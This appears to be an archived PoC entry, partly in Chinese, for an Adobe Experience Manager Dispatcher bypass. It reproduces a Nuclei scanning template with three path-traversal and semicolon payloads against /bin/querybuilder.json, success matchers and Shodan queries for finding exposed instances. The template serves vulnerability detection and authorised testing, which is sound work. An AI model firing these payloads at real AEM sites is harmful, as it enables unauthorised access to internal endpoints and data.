---
title: 'aem-dispatcher-bypass: Adobe Experience Manager - Dispatcher Bypass'
cve: ''
severity: 中危
type: ''
vendor: adobe
product: Adobe Experience Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-dispatcher-bypass.yaml
biupoc_url: https://poc.biu.life/ti/CZJVV-7mTTvfnCukjQkwIOzV2vKsmm05shTiAt3UYX6eUZQ3lo-epdRfJjKiwNfbhz8f0lJcAMWDWLbwUDAhb6IhFIpXxhWhM7yY8Dq0xraY
references:
- https://www.tenable.com/plugins/was/115061
- https://experienceleague.adobe.com/en/docs/experience-cloud-kcs/kbarticles/ka-27832
- https://slcyber.io/research-center/finding-critical-bugs-in-adobe-experience-manager/
- https://pentest-tools.com/vulnerabilities-exploits/adobe-aem-dispatcher-415-rules-bypass_1536
- https://www.linkedin.com/pulse/aem-dispatcher-misconfiguration-journey-from-low-fadaeizadeh-bidari-ir0mf
- https://github.com/escalate/aem-dispatcher-security-scan
- https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/aem-adobe-experience-cloud.html
- https://labs.detectify.com/writeups/undocumented-authentication-bypass-issue-in-aem-package-manager-blog-updated/
- https://www.pentestpartners.com/security-blog/quick-wins-with-adobe-experience-manager/
- https://adapt.to/2019/presentations/adaptto2019-securing-aem-webapps-by-hacking-them-mikhail-egorov.pdf
---

# aem-dispatcher-bypass: Adobe Experience Manager - Dispatcher Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CZJVV-7mTTvfnCukjQkwIOzV2vKsmm05shTiAt3UYX6eUZQ3lo-epdRfJjKiwNfbhz8f0lJcAMWDWLbwUDAhb6IhFIpXxhWhM7yY8Dq0xraY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Adobe Experience Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detected potential Adobe Experience Manager (AEM) Dispatcher misconfigurations that could have allowed bypassing request filtering, exposing internal endpoints, or permitting unauthorised access to restricted resources.

## PoC

```yaml
id: aem-dispatcher-bypass

info:
  name: Adobe Experience Manager - Dispatcher Bypass
  author: DhiyaneshDK,assetnote
  severity: medium
  description: |
    Detected potential Adobe Experience Manager (AEM) Dispatcher misconfigurations that could have allowed bypassing request filtering, exposing internal endpoints, or permitting unauthorised access to restricted resources.
  reference:
    - https://docs.google.com/presentation/d/1PypHgd0r3ZVII7e5fLX5JjZIJQfAsMEydLnug0yFb9k/edit#slide=id.g37d60d13275_0_7
    - https://docs.google.com/presentation/d/1PypHgd0r3ZVII7e5fLX5JjZIJQfAsMEydLnug0yFb9k/edit#slide=id.g38aaa0ee08d_0_20
    - https://docs.google.com/presentation/d/1PypHgd0r3ZVII7e5fLX5JjZIJQfAsMEydLnug0yFb9k/edit#slide=id.g37f32161a1b_0_38
  metadata:
    verified: true
    max-request: 1
    vendor: adobe
    product: experience_manager
    shodan-query:
      - http.title:"aem sign in"
      - http.component:"adobe experience manager"
      - cpe:"cpe:2.3:a:adobe:experience_manager"
  tags: adobe,aem,dispatcher,vuln

http:
  - raw:
      - |
        GET {{paths}} HTTP/1.1
        Host: {{Hostname}}

    payloads:
      paths:
        - "/graphql/execute.json/..%2f../bin/querybuilder.json"
        - "/bin/querybuilder.json;x='x/.ico/y'"
        - "/bin/querybuilder.json;x='x/graphql/execute/json/y'"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"success":true'
          - '"results":'
          - '"hits":'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402206c4b9c973833ee29491cb40c31e6e2eac1a4b9ae6aad955fac6160582ea1dde802200a2aa8bc718a337ce4e5a3c8ea251379a7b41f68bf098dd5d5870c6488736d61:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-dispatcher-bypass-adobe-experience-manager-dispatcher-bypass.yaml`](../../pocs/2025/2025_aem-dispatcher-bypass-adobe-experience-manager-dispatcher-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-dispatcher-bypass.yaml
- https://www.tenable.com/plugins/was/115061
- https://experienceleague.adobe.com/en/docs/experience-cloud-kcs/kbarticles/ka-27832
- https://slcyber.io/research-center/finding-critical-bugs-in-adobe-experience-manager/
- https://pentest-tools.com/vulnerabilities-exploits/adobe-aem-dispatcher-415-rules-bypass_1536
- https://www.linkedin.com/pulse/aem-dispatcher-misconfiguration-journey-from-low-fadaeizadeh-bidari-ir0mf
- https://github.com/escalate/aem-dispatcher-security-scan
- https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/aem-adobe-experience-cloud.html
- https://labs.detectify.com/writeups/undocumented-authentication-bypass-issue-in-aem-package-manager-blog-updated/
- https://www.pentestpartners.com/security-blog/quick-wins-with-adobe-experience-manager/
- https://adapt.to/2019/presentations/adaptto2019-securing-aem-webapps-by-hacking-them-mikhail-egorov.pdf
